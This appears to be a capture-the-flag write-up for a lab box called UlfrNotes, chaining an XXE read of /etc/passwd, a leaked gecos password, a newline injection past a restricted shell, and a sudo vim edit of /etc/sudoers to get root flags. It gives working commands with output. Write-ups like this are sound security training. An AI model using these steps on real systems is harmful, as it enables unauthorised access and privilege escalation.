## The box

UlfrNotes is an Express app with an XML note import. The chain is an XXE read of /etc/passwd, a gecos field that leaks the SSH password, a restricted shell with a newline filter bypass, and a sudo vim rule with an exact argv match.

## XXE in the notes import

Login is admin:password. The POST /notes route parses the XML body with libxml entity resolution. Network entities come back empty because of NONET, but file:// reads work, and www-data can read /etc/passwd:

```bash
$ curl -s -X POST http://target:PORT/notes -b cookie.txt \
  -H "Content-Type: application/xml" --data @xxe.xml
... TL:x:1000:1000:n3sTc0n83k)m,...
```

The user TL has the SSH password sitting in the gecos field.

## The restricted shell

SSH drops into /usr/local/bin/tlsh, a small bash script rather than a binary. It whitelists ls, pwd, id and cat, rejects a set of shell metacharacters with grep, then runs the line through bash -c. The filter misses newlines, and the whitelist only checks the first word:

```bash
$ ssh host $'id\ncat flag.txt'
uid=1000(tl)
nestcon{ns3m_user_ecf923a72ac0}
```

## Root, sudo vim

sudo -l gives (root) NOPASSWD: /usr/bin/vim /etc/sudoers with an exact argv match, so extra arguments fall out of the rule. Driving vim through a pty with delayed keystrokes appends tl to the sudoers file:

```bash
$ sudo /usr/bin/vim /etc/sudoers
:append
tl ALL=(ALL:ALL) NOPASSWD: ALL
.
:wq!
$ sudo cat /root/flag.txt
nestcon{ns3m_root_8284e9e3dc8e}
```

Details that matter: vim marks the file readonly so the write needs the bang, and a crashed session leaves a .swp file that only triggers the recovery warning.
